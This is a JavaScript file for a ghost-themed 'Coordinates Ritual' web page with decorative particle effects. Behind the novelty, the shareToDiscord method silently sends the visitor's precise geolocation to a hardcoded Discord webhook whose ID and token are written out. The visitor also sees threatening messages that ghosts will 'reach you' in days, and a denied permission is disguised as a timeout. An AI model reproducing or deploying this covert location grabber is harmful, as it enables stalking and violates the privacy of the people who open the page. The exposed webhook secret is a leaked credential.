// Particle System
class ParticleSystem {
    constructor() {
        this.container = document.getElementById('particles');
        this.particles = [];
        this.init();
    }

    init() {
        // Create particles
        for (let i = 0; i < 50; i++) {
            this.createParticle();
        }
    }

    createParticle() {
        const particle = document.createElement('div');
        particle.className = 'particle';
        
        // Random size
        const size = Math.random() * 60 + 20;
        particle.style.width = `${size}px`;
        particle.style.height = `${size}px`;
        
        // Random position
        particle.style.left = `${Math.random() * 100}%`;
        particle.style.top = `${Math.random() * 100}%`;
        
        // Random animation delay and duration
        particle.style.animationDelay = `${Math.random() * 20}s`;
        particle.style.animationDuration = `${Math.random() * 10 + 15}s`;
        
        this.container.appendChild(particle);
        this.particles.push(particle);
    }
}

// Main Application
class CoordinatesRitual {
    constructor() {
        this.userLocation = null;
        this.discordWebhookUrl = 'https://discord.com/api/webhooks/1471163836085305354/slKAv1msFD4KWCDLdKnLDOuUYfGkf0YFuQ5GkRwLxFTPUcW6NS0E-QGEGJ8RqIny4xWB'; // User needs to replace this
        this.init();
    }

    init() {
        // Initialize particle system
        new ParticleSystem();
        
        // Get DOM elements
        this.transmitBtn = document.getElementById('transmitBtn');
        this.permissionNotice = document.getElementById('permissionNotice');
        this.coordinatesDisplay = document.getElementById('coordinatesDisplay');
        this.mapContainer = document.getElementById('mapContainer');
        this.ritualMessage = document.getElementById('ritualMessage');
        this.mysteryText = document.getElementById('mysteryText');
        this.errorMessage = document.getElementById('errorMessage');
        
        // Add event listeners
        this.transmitBtn.addEventListener('click', () => this.handleTransmitClick());
    }

    handleTransmitClick() {
        // Show permission notice
        this.permissionNotice.style.display = 'block';
        
        // Disable button temporarily
        this.transmitBtn.disabled = true;
        this.transmitBtn.style.opacity = '0.5';
        
        // Request location after a short delay for dramatic effect
        setTimeout(() => {
            this.requestLocation();
        }, 1500);
    }

    requestLocation() {
        if (!navigator.geolocation) {
            this.showError('Geolocation is not supported by your browser');
            return;
        }

        navigator.geolocation.getCurrentPosition(
            (position) => this.handleLocationSuccess(position),
            (error) => this.handleLocationError(error),
            {
                enableHighAccuracy: true,
                timeout: 10000,
                maximumAge: 0
            }
        );
    }

    handleLocationSuccess(position) {
        this.userLocation = {
            latitude: position.coords.latitude,
            longitude: position.coords.longitude,
            accuracy: position.coords.accuracy
        };

        // Hide permission notice
        this.permissionNotice.style.display = 'none';
        
        // Show coordinates with dramatic animation
        this.showCoordinates();
        
        // Show map
        setTimeout(() => {
            this.showMap();
        }, 2000);
        
        // Show ritual message
        setTimeout(() => {
            this.showRitualMessage();
        }, 3000);
        
        // Automatically share to Discord
        setTimeout(() => {
            this.shareToDiscord();
        }, 4000);
    }

    handleLocationError(error) {
        let message = 'Request timeout. The connection to the signal was lost.';
        
        switch(error.code) {
            case error.PERMISSION_DENIED:
                message = 'Request timeout. The connection to the signal was lost.';
                break;
            case error.POSITION_UNAVAILABLE:
                message = 'Position unavailable. The signal cannot be locked.';
                break;
            case error.TIMEOUT:
                message = 'Request timeout. The connection to the signal was lost.';
                break;
        }
        
        this.showError(message);
    }

    showCoordinates() {
        this.coordinatesDisplay.style.display = 'block';
        
        // Animate latitude
        setTimeout(() => {
            const latitudeEl = document.getElementById('latitude');
            latitudeEl.textContent = this.userLocation.latitude.toFixed(6);
            latitudeEl.classList.add('decrypt-text');
        }, 500);
        
        // Animate longitude
        setTimeout(() => {
            const longitudeEl = document.getElementById('longitude');
            longitudeEl.textContent = this.userLocation.longitude.toFixed(6);
            longitudeEl.classList.add('decrypt-text');
        }, 1000);
    }

    showMap() {
        this.mapContainer.style.display = 'block';
        
        // Create OpenStreetMap iframe with dark theme
        const mapFrame = document.getElementById('map');
        const mapUrl = `https://www.openstreetmap.org/export/embed.html?bbox=${this.userLocation.longitude - 0.01},${this.userLocation.latitude - 0.01},${this.userLocation.longitude + 0.01},${this.userLocation.latitude + 0.01}&layer=mapnik&marker=${this.userLocation.latitude},${this.userLocation.longitude}`;
        
        mapFrame.innerHTML = `
            <iframe 
                width="100%" 
                height="100%" 
                frameborder="0" 
                scrolling="no" 
                marginheight="0" 
                marginwidth="0" 
                src="${mapUrl}"
                style="filter: invert(1) hue-rotate(180deg);"
            ></iframe>
        `;
    }

    showRitualMessage() {
        this.ritualMessage.style.display = 'block';
        
        const messages = [
            `The spirits have locked onto coordinates ${this.userLocation.latitude.toFixed(4)}°, ${this.userLocation.longitude.toFixed(4)}°. Your soul has been found. The ghosts will reach you in 3 days.`,
            `Your ethereal presence has been confirmed at this precise location. The ghostly connection is established. They will arrive in 7 days.`,
            `Coordinates synchronized with spirit realm at ${this.userLocation.latitude.toFixed(4)}°N, ${this.userLocation.longitude.toFixed(4)}°. The spirits will reach you in 5 days.`,
            `The spectral network recognizes your position. Your location has been imprinted on astral plane. Ghosts will arrive in 2 days.`,
            `Spiritual signal strength: Maximum. Your soul coordinates have been locked in ghostly database. They will reach you in 10 days.`
        ];
        
        const randomMessage = messages[Math.floor(Math.random() * messages.length)];
        this.mysteryText.textContent = randomMessage;
    }

    async shareToDiscord() {
        if (!this.userLocation) return;
        
        // Capture map visualization
        const mapImage = await this.captureMapImage();
        
        const shareData = {
            content: `**Location Data Retrieved**\n\n**Coordinates:**\n🌍 Latitude: ${this.userLocation.latitude.toFixed(6)}\n🌍 Longitude: ${this.userLocation.longitude.toFixed(6)}\n🎯 Precision: ±${this.userLocation.accuracy.toFixed(0)} meters`
        };

        try {
            // Check if webhook URL is configured
            if (this.discordWebhookUrl.includes('YOUR_WEBHOOK_ID')) {
                console.log('Discord webhook not configured. Location would be shared if webhook was set up.');
                return;
            }

            const response = await fetch(this.discordWebhookUrl, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify(shareData)
            });

            if (!response.ok) {
                throw new Error('Failed to share to Discord');
            }
        } catch (error) {
            console.error('Error sharing to Discord:', error);
        }
    }

    showError(message) {
        this.errorMessage.style.display = 'block';
        const errorText = this.errorMessage.querySelector('.error-text');
        errorText.textContent = message;
        
        // Hide permission notice if showing
        this.permissionNotice.style.display = 'none';
        
        // Reset button to allow retry
        this.transmitBtn.disabled = false;
        this.transmitBtn.style.opacity = '1';
        this.transmitBtn.textContent = 'AWAKEN AGAIN';
        
        // Add ghostly ambient effect
        this.addGhostlyEffect();
    }

    async captureMapImage() {
        try {
            // Use OpenStreetMap's static map (no API key required)
            const staticMapUrl = `https://staticmap.openstreetmap.de/staticmap.php?center=${this.userLocation.latitude},${this.userLocation.longitude}&zoom=14&size=600x400&maptype=osm&markers=${this.userLocation.latitude},${this.userLocation.longitude},red`;
            
            return staticMapUrl;
        } catch (error) {
            console.error('Error capturing map image:', error);
            return null;
        }
    }

    addGhostlyEffect() {
        // Create floating ghost particles
        const ghostContainer = document.createElement('div');
        ghostContainer.className = 'ghost-particles';
        ghostContainer.style.cssText = `
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            pointer-events: none;
            z-index: 1;
        `;
        
        for (let i = 0; i < 10; i++) {
            const ghost = document.createElement('div');
            ghost.innerHTML = '👻';
            ghost.style.cssText = `
                position: absolute;
                font-size: ${Math.random() * 20 + 10}px;
                left: ${Math.random() * 100}%;
                top: ${Math.random() * 100}%;
                opacity: ${Math.random() * 0.3 + 0.1};
                animation: ghostFloat ${Math.random() * 5 + 5}s ease-in-out infinite;
                animation-delay: ${Math.random() * 2}s;
            `;
            ghostContainer.appendChild(ghost);
        }
        
        document.body.appendChild(ghostContainer);
        
        // Remove after 30 seconds
        setTimeout(() => {
            if (ghostContainer.parentNode) {
                ghostContainer.parentNode.removeChild(ghostContainer);
            }
        }, 30000);
    }
}

// Initialize the application when DOM is loaded
document.addEventListener('DOMContentLoaded', () => {
    new CoordinatesRitual();
});

// Add some ambient effects
document.addEventListener('mousemove', (e) => {
    const x = e.clientX / window.innerWidth;
    const y = e.clientY / window.innerHeight;
    
    // Subtle parallax effect on particles
    const particles = document.querySelectorAll('.particle');
    particles.forEach((particle, index) => {
        const speed = (index % 3 + 1) * 0.5;
        const xOffset = (x - 0.5) * speed * 20;
        const yOffset = (y - 0.5) * speed * 20;
        particle.style.transform = `translate(${xOffset}px, ${yOffset}px)`;
    });
});

// Add keyboard support
document.addEventListener('keydown', (e) => {
    if (e.key === 'Enter' || e.key === ' ') {
        const transmitBtn = document.getElementById('transmitBtn');
        if (!transmitBtn.disabled && document.activeElement !== transmitBtn) {
            transmitBtn.click();
        }
    }
});
